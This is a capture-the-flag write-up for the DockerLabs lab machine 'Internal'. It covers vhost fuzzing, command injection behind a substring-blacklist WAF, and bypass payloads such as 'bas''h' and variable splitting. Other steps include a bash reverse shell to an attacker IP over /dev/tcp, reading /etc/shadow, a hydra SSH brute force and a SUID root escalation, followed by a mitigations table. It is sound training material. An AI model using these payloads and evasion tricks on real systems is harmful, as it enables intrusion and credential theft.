# 🗄 Internal — CTF | DockerLabs

> _"Military-grade backup & vault system. Your data, your keys, your control."_

Writeup for the vulnerable machine **Internal** from [DockerLabs](https://dockerlabs.es/). Full walkthrough from initial reconnaissance to **root** — via a virtual host, command injection behind a WAF, a clever WAF bypass, an SSH brute force, and a custom SUID binary.

|  |  |
|---|---|
| **Platform** | DockerLabs |
| **Difficulty** | Medium |
| **Techniques** | Web recon · vhost fuzzing · Command injection · WAF bypass · Reverse shell · SSH brute force (hydra) · SUID binary privesc |
| **Target IP** | `172.17.0.2` |
| **Attacker IP** | `172.17.0.1` |

* * *

## 📑 Table of Contents

1. [Reconnaissance](#-1-reconnaissance)
2. [Web enumeration & vhost fuzzing](#-2-web-enumeration--vhost-fuzzing)
3. [Command injection behind a WAF](#-3-command-injection-behind-a-waf)
4. [Mapping & bypassing the WAF](#-4-mapping--bypassing-the-waf)
5. [Reverse shell & enumeration](#-5-reverse-shell--enumeration)
6. [Becoming `vault` — SSH brute force](#-6-becoming-vault--ssh-brute-force)
7. [Privilege escalation — SUID `vaultctl`](#-7-privilege-escalation--suid-vaultctl)
8. [Attack chain summary](#-attack-chain-summary)
9. [Mitigations](#-mitigations)
10. [References](#-references)

* * *

## 🔍 1. Reconnaissance

We start with a service scan.

```bash
nmap -sV -sC 172.17.0.2
```

![nmap scan](assets/01-nmap.png)

Two ports are open — **22/tcp** (OpenSSH 9.6p1) and **80/tcp** (Apache 2.4.58). The HTTP page redirects to `http://internal.dl`, so we add that to `/etc/hosts` and start from the web.

* * *

## 🌐 2. Web enumeration & vhost fuzzing

The site is a "backup & vault" themed page — lots of *"military-grade / AES-256 encryption"* flavor text, but nothing to attack on the main host.

![internal.dl website](assets/02-website.png)

So we look for virtual hosts on the `internal.dl` domain:

```bash
ffuf -u http://172.17.0.2 -H "Host: FUZZ.internal.dl" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
```

![vhost fuzzing](assets/03-vhost-ffuf.png)

A `backup` vhost is found. We add `backup.internal.dl` to `/etc/hosts` and open it.

* * *

## 💉 3. Command injection behind a WAF

`backup.internal.dl` is a **SysVault Backup Manager**.

![backup panel](assets/04-backup-panel.png)

It has a **Directory Inspector** that takes a path and runs a shell command on it — note the **"SHELL EXEC"** tag. This is command injection, but there's a WAF in front of it. The obvious injection is blocked:

```
/etc/shadow | cat /etc/shadow
```

![WAF block](assets/05-waf-block.png)

*"Blacklist: Dangerous command detected in path."* So instead of guessing, we **map** what the WAF actually blocks.

* * *

## 🧩 4. Mapping & bypassing the WAF

The pipe `|` is **allowed**, so we can inject. The WAF blocks command names (`cat`, `bash`, …) as a substring, so our first bypass is to split the command name across variables — the blocked word never appears in the input:

```
/home | a=c b=at $a$b /etc/shadow
```

![variable-split RCE](assets/06-varbuild-rce.png)

It runs — `cat` reads `/etc/shadow` (permission denied, but the command executed). **RCE confirmed.**

A reverse shell needs `bash`, and setting variables needs a separator. We try `;`:

```
/home | b=ba;s=sh;$b$s -c "..."
```

![semicolon blocked](assets/07-semicolon-block.png)

*"Suspicious operator detected."* — `;` and `&&` are filtered, so the variable trick won't work for the shell.

### The working bypass — empty quotes

Instead of variables, we break the word `bash` with **empty quotes** (`bas''h`). The shell strips the `''` at runtime so it still runs `bash`, but the WAF never sees the word. No `;` needed — the pipe is already allowed:

```
/var/log | bas''h -c 'bas''h -i >& /dev/tcp/172.17.0.1/4444 0>&1'
```

![reverse shell payload](assets/08-revshell-payload.png)

> ⚠ **Important detail:** a blacklist WAF that matches literal substrings is trivially defeated, because the shell normalises the input *after* the WAF sees it. `bas''h`, `b\ash`, `$a$b` and `${IFS}` all evaluate to the same command the filter was trying to block.

* * *

## 🐚 5. Reverse shell & enumeration

The listener catches the shell. We upgrade the TTY and hunt for SUID binaries:

```bash
# listener
nc -lvnp 4444
# upgrade tty
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl-Z, then: stty raw -echo; fg , then: export TERM=xterm
find / -perm -4000 -type f 2>/dev/null
```

![www-data shell + SUID](assets/09-shell-suid.png)

Everything is standard except `/usr/local/bin/vaultctl`, a **custom SUID binary**. But we can't run it — it's `-rwsr-xr--` owned by `root:vault`, and we're `www-data` (not in the `vault` group). So first we need to become **`vault`**.

* * *

## 🔑 6. Becoming `vault` — SSH brute force

Looking around `/opt`:

```bash
ls -la /opt
more /opt/.vault_pass.txt
```

![vault password list](assets/10-vaultpass-wordlist.png)

`/opt/.vault_pass.txt` is a list of candidate passwords. Port 22 is open and there's a `vault` user — so this is a wordlist to brute force the SSH login:

```bash
hydra -l vault -P vaultpass ssh://172.17.0.2
```

![hydra](assets/11-hydra.png)

Password found: **`Yk8$pZ5@cN4!`**

* * *

## 👑 7. Privilege escalation — SUID `vaultctl`

We SSH in as `vault` and simply run the SUID `vaultctl`. It's owned by root with the SUID bit set, so running it drops straight into a root shell — nothing else needed:

```bash
ssh vault@172.17.0.2
/usr/local/bin/vaultctl
whoami   # root
```

![vault to root](assets/12-vault-to-root.png)

Root shell obtained. We grab the flag:

```bash
more /home/vault/flag.txt
```

![flag](assets/13-flag.png)

```
FLAG{CMD_1NJ3CT10N_M4ST3R_W4F_BYP4SS3D}
```

🎉 **System pwned.**

* * *

## 🧩 Attack chain summary

```
Web recon  ──►  vhost: backup.internal.dl  ──►  Directory Inspector (SHELL EXEC)
                                                        │
                                   WAF bypass (bas''h + pipe)  ──►  RCE / reverse shell
                                                        │
                                                        ▼
                             www-data  ──►  SUID vaultctl (root:vault, can't run yet)
                                                        │
                        /opt/.vault_pass.txt  ──►  hydra SSH  ──►  vault : Yk8$pZ5@cN4!
                                                        │
                                            run vaultctl (SUID root)  ──►  🏁 ROOT
```

* * *

## 🛡 Mitigations

| Flaw | Recommendation |
|---|---|
| Shell command built from user input (Directory Inspector) | Never pass user input to a shell; use safe APIs and strict allow-lists |
| Blacklist WAF matching literal substrings | Blacklists are bypassable; prefer allow-lists and fix the injection itself, not the symptoms |
| Password list left world-readable in `/opt` | Never store credential lists on disk; restrict permissions on sensitive files |
| Weak/brute-forceable SSH password | Enforce strong passwords, rate-limiting / fail2ban, and key-based auth |
| SUID binary granting an easy root shell | Avoid custom SUID helpers; if required, drop privileges and validate every action |

* * *

## 📚 References

- [GTFOBins](https://gtfobins.github.io/)
- [PayloadsAllTheThings — Command Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection)
- [DockerLabs](https://dockerlabs.es/)
